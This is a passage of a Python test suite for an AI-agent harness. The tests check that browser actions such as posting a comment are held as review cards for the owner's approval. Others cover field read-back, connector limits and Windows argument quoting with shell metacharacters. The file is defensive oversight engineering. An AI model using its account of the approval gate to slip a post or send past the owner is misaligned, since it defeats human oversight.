    heard = '\n'.join([*told, *map(str, events.take(s, tid))])
    assert out['performed'] and 'Reference PR-7731' in heard, f'the page that came back was not told: {heard[:400]}'
    assert 'PR-7731' not in json.dumps(out), "the card says what ran, never the whole page"


class APostIsOnlyEverAPostCard(unittest.TestCase):
    """A real-data replay: words stood in a composer, and the agent's click on its Post was held as a click card ("Post your comment on Reddit")
    - his press ran a click, no signature went under it, the record said a click ran and not that a post went. One act, one road: the
    composer's own send while it holds words is refused (into_post), and the agent raises the post card; any other control
    is judged as ever. Invented people; the composer's structure (its words, its send controls) is read on the page, stood in here."""
    WORDS = 'Same here - the wheels wore out after a year, the frame is fine.'
    NOW = ('- textbox "Join the conversation" [ref=e9]\n- button "Bold" [ref=e10]\n- button "Comment" [ref=e11]\n- button "Reply" [ref=e12]\n'
           '- button "Delete" [ref=e13]')

    def setUp(self):
        from taskuary import connectorcatalog as cat
        self.thread = 'https://www.' + cat.by_type('reddit')['hosts'][0] + '/r/strollers/comments/abc/wheels/'
        self.s = MemoryStore(); self.tid = Factory(self.s).task('Answer the stroller thread')
        self.composer = {'post': True, 'words': True, 'sends': ['comment', 'reply']}

    def check(self, ref):
        "One click on the page as the gate reads it - the judge reads every click as speaking for him. -> (the refusal or '', the cards waiting)."
        pg = {'url': self.thread, 'open': True, 'elements': self.NOW, 'name': 'Reddit', 'fields': [], 'typed': ''}
        speaks = {'big': True, 'kind': 'speaks', 'sure': True, 'irreversible': True, 'what': 'Post your comment on Reddit in r/strollers'}
        page = SimpleNamespace(js=lambda src: {**self.composer, 'url': self.thread})
        bg._PAGES['run1'] = pg
        with mock.patch.object(bg, 'page', return_value=pg), verdict(speaks), mock.patch.object(bg, 'watch', None), \
             mock.patch.object(bg, '_run', lambda sid, a, w, t: (0, '')), mock.patch('taskuary.signin.acting', lambda *a, **k: None), \
             mock.patch('taskuary.signin.looking', lambda sid, f, default=None: f(page)):
            out = bg.check(self.s, self.tid, 'run1', f"agent-browser click '{ref}'", Brain(None))
        return (gate.reason(out) if out else ''), [r for r in self.s._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (self.tid,))]

    def test_the_composers_own_send_holding_words_is_a_post_card_never_a_click_card(self):
        for ref in ('@e11', '@e12'):
            no, held = self.check(ref)
            self.assertIn('sends the post box on', no); self.assertIn('propose, kind post', no)
            self.assertEqual(held, [], 'no click card stands for a post')

    def test_another_control_or_an_empty_composer_is_judged_as_ever(self):
        no, held = self.check('@e13')
        self.assertNotIn('post box', no); self.assertEqual(len(held), 1)
        self.s._exec("UPDATE review SET Status='closed_unsent' WHERE TaskId=? AND Status='pending'", (self.tid,))
        self.composer['words'] = False
        no, held = self.check('@e11')
        self.assertNotIn('post box', no); self.assertEqual(len(held), 1)


def test_typing_in_a_posts_box_runs_only_its_send_waits_for_his_post_card():
    """Typing in a post's box put nothing up, yet it was refused before any card - the agent could not even set the post out on its page. Only
    the box's own send waits for his press on a post card (APostIsOnlyEverAPostCard); words and keys in the box run, as in any box."""
    s = MemoryStore(); tid = Factory(s).task('Post the four-day close')
    url = 'https://social.example.com/compose/post'
    for cmd in ("agent-browser fill @e9 'Day four, done.'", "agent-browser keyboard type 'Day four'", 'agent-browser press Control+a'):
        with mock.patch('taskuary.signin.looking', lambda sid, f, default=None: {'post': True, 'words': True, 'sends': ['post'], 'url': url}), \
             mock.patch.object(bg, 'page', return_value={'url': url, 'elements': '- textbox "Post text" [ref=e9]'}), verdict({'big': False, 'what': 'a key'}):
            out = bg.check(s, tid, 'run1', cmd, Brain({}))
        assert 'post box' not in (gate.reason(out) if out else ''), cmd


def test_a_fill_into_a_box_the_page_makes_editable_says_what_it_holds_never_empty():
    """The incident, 2026-12-09: a composer (a box the page makes editable) was filled, and the fill answered "the box is empty after it" - its
    value is nothing, its words are its text. Read back by its text where its value says nothing; empty only where both are."""
    bg._PAGES['run1'] = {'url': 'https://social.example.com/compose/post', 'name': 'social.example.com', 'elements': '- textbox "Post text" [ref=e9]'}
    def after(value, text):
        reads = {'value': value, 'text': text}
        with mock.patch.object(bg, 'outcome', lambda *a, **k: ''), mock.patch.object(bg, '_run', lambda sid, a, w, t: (0, reads[a[1]]) if a[0] == 'get' else (0, '')):
            return bg.after(None, None, 'run1', "agent-browser fill @e9 'Day four, done.'", 0)
    assert after('', 'Day four, done.').endswith(' - the box holds it') and not bg.failed(after('', 'Day four, done.'))
    assert after('', 'something else').endswith(' - the box holds "something else"')
    assert bg.failed(after('', '')), 'empty only where its text is empty too'


def test_a_connected_networks_site_says_what_its_connection_carries_from_the_catalogue():
    """The replay of his social-posts task: on x.com, connected, the agent was told the card carries "its picture or video" - X's connection
    refuses any video, so a video for X had no road that worked. What a connection carries is the catalogue's one fact (connectorcatalog.carries),
    said the same on its site as in its post tool."""
    from taskuary import connectorcatalog as cat
    s = MemoryStore()
    for t in ('linkedin', 'x'):
        c = s.get_connector_by_type(t)
        s.save_connector({'ConnectorId': c['ConnectorId'], 'Active': 1, 'Secret': 'stand-in',
                          'ConfigJson': json.dumps({'member_name': 'Alex Doyle', 'author': 'urn:li:person:ALEX1', 'handle': 'alexdoyle'})}, 'owner')
    on_li, on_x = bg.card_site(s, 'https://www.linkedin.com/feed/'), bg.card_site(s, 'https://x.com/home')
    assert cat.carries(cat.action_for('linkedin_post'))[1:-1] in on_li and 'video' in on_li, on_li
    assert cat.carries(cat.action_for('x_post'))[1:-1] in on_x and 'no video' in on_x, on_x


def test_the_browser_says_one_truth_of_what_waits_the_rulebooks():
    """A fresh review, 2026-12-11: the browser tool's description and the guide's TURN_LINE said a press that sends his details waits for his
    press, while presspolicy runs his own details typed into a form (private_fill, #4) and gate.brief('browser') says so. What waits is said
    once, written from the rulebook (HOLD_LINE); the tool's description says what the tool does."""
    from taskuary import agenttools
    assert pp.decide([pp.act('private_fill', '')])[0] == pp.RUN and 'his own details in it too' in browserview.HOLD_LINE
    for said in (agenttools.TOOLS['browser'][1], browserview.TURN_LINE):
        assert 'details' not in said, said


def test_the_hold_is_briefed_only_on_the_roads_that_read_it():
    """A fresh review, 2026-12-11: gate.brief's shell branch had no caller and promised "his Dismiss is its answer", untrue on ACP (a no is an
    option id, its words told by the one road). Only the browser and the desktop read a brief; any other road is no road."""
    assert gate.brief('browser') == browserview.HOLD_LINE and 'HELD for the owner' in gate.brief('desktop')
    try: gate.brief('shell'); raise AssertionError('a brief for a road nothing reads')
    except KeyError: pass


import os, pytest
@pytest.mark.skipif(os.name != 'nt', reason='the Windows launcher')
def test_a_pipe_inside_an_argument_reaches_the_program_whole(tmp_path, monkeypatch):
    """gh's own --jq '{a:[.b[]|{c}]}', typed in PowerShell: the .cmd launcher's line was cut by cmd.exe at the `|` - "'{c' is not recognized"
    (11 tasks in two weeks, found 2026-12-28). Every argument arrives as it was typed, on a source run and packaged."""
    import json, subprocess, sys
    from taskuary import gate
    (tmp_path / 'git.exe').write_bytes(gate.exe_of(tmp_path, 'git'))
    assert gate.is_gate(tmp_path / 'git.exe') and gate.exe_of(tmp_path, 'git') == (tmp_path / 'git.exe').read_bytes()
    monkeypatch.delenv('TASKUARY_WALLED', raising=False)      # ...git outside the wall is the real git's own: no server is asked
    show = tmp_path / 'real'; show.mkdir()
    (show / 'show.py').write_text('import sys, json; print(json.dumps(sys.argv[1:]))')
    (show / 'git.exe').write_bytes(_echo(show / 'show.py'))
    want = ['--jq', '{state,checks:[.items[]|{name,n:(.x|length)}]}', '--body', 'a & b > c 100% ^d', 'two words']
    line = ' '.join("'" + w + "'" for w in want)
    p = subprocess.run(['powershell', '-NoProfile', '-Command', f"$env:PATH = '{tmp_path};{show};' + $env:PATH; git {line}"], capture_output=True, text=True, timeout=50)
    assert json.loads(p.stdout) == want, p.stdout + p.stderr


def _echo(script) -> bytes:
    "A real program that prints its arguments, made of the same launcher."
    import io, sys, zipfile
    from pathlib import Path
    from taskuary import gate
    z = io.BytesIO()
    with zipfile.ZipFile(z, 'w') as f: f.writestr('__main__.py', Path(script).read_text())
    return (Path(gate.__file__).parent / 'launcher' / 't64.exe').read_bytes() + f'#!"{sys.executable}"\r\n'.encode() + z.getvalue()


def test_words_that_answer_a_click_are_marked_in_every_frame_before_the_page_is_read():
    # a workflow builder, 2026-12-30: a picker drawn as plain words had no ref, so its agent handed the owner a pick a person makes with one press
    from taskuary import browsergate, browserview, signin, spawn
    asked, order = [], []
    class Cdp:
        session, events = 'page', []
        def call(self, method, params=None, top=False, timeout=10.0):
            if method == 'Page.getFrameTree': return {'frameTree': {'frame': {'id': 'top'}, 'childFrames': [{'frame': {'id': 'same'}}]}}
            if method == 'Target.getTargets': return {'targetInfos': [{'type': 'iframe', 'targetId': 'T1', 'parentFrameId': 'top'},
                                                                      {'type': 'iframe', 'targetId': 'T2', 'parentFrameId': 'another tab'}, {'type': 'page', 'targetId': 'P'}]}
            if method == 'Target.attachToTarget': return {'sessionId': params['targetId']}
            if method == 'Runtime.enable':
                here = ['top', 'same'] if self.session == 'page' else ['far']
                self.events += [{'method': 'Runtime.executionContextCreated', 'params': {'context': {'id': f, 'auxData': {'isDefault': own, 'frameId': f}}}}
                                for f in here for own in (True, False)]
            if method == 'Runtime.evaluate':
                asked.append((self.session, params['contextId'], params['expression'].endswith('(true)'))); order.append('mark'); return {'result': {'value': 1}}
            return {}
        def drain(self): out = list(self.events); self.events.clear(); return out
        def close(self): order.append('closed')
    def output(cmd, wait, **kw): order.append(cmd[-3]); return 0, ''
    with mock.patch.object(signin, 'connect', lambda sid: Cdp()), mock.patch.object(browserview, 'program', lambda: 'agent-browser'), \
         mock.patch.object(browserview, '_cli', lambda sid: {}), mock.patch.object(browserview, 'unstick', lambda *a, **k: False), mock.patch.object(spawn, 'output', output):
        browsergate._run('s-1', ['snapshot', '-i', '-c'], 5, 'look')
    assert asked == [('page', 'top', False), ('page', 'same', True), ('T1', 'far', True)], 'each frame of this page once, in its own world - never another tab'
    assert order == ['mark', 'mark', 'mark', 'closed', 'snapshot']
    # ...a browser that does not answer never costs the agent its read
    with mock.patch.object(signin, 'connect', side_effect=signin.SignInError('gone')): assert browsergate.pressable('s-1') == 0


def test_a_control_off_the_screen_is_scrolled_to_and_the_act_made_once_more(monkeypatch):
    "agent-browser refused a click on a link further down the page, and the agent was left to work out the scroll (2026-12-31)."
    from taskuary import browsergate as bg
    off, ran = "Element '@e30' is outside the viewport, so the click would not reach it", []
    def ran_(answers): ran.clear(); it = iter(answers); monkeypatch.setattr(bg, '_ran', lambda sid, args, *a, **k: (ran.append(args), next(it))[1])
    ran_([(1, off), (0, ''), (0, 'done')]); assert bg._run('s', ['click', '@e30'], 5, 'act') == (0, 'done')
    assert ran == [['click', '@e30'], ['scrollintoview', '@e30'], ['click', '@e30']]
    ran_([(1, "Element '@e30' is covered by <p>")]); assert bg._run('s', ['click', '@e30'], 5, 'act')[0] == 1 and len(ran) == 1      # ...any other refusal is the agent's to read
    ran_([(1, off), (1, 'gone')]); assert bg._run('s', ['click', '@e30'], 5, 'act') == (1, off) and len(ran) == 2


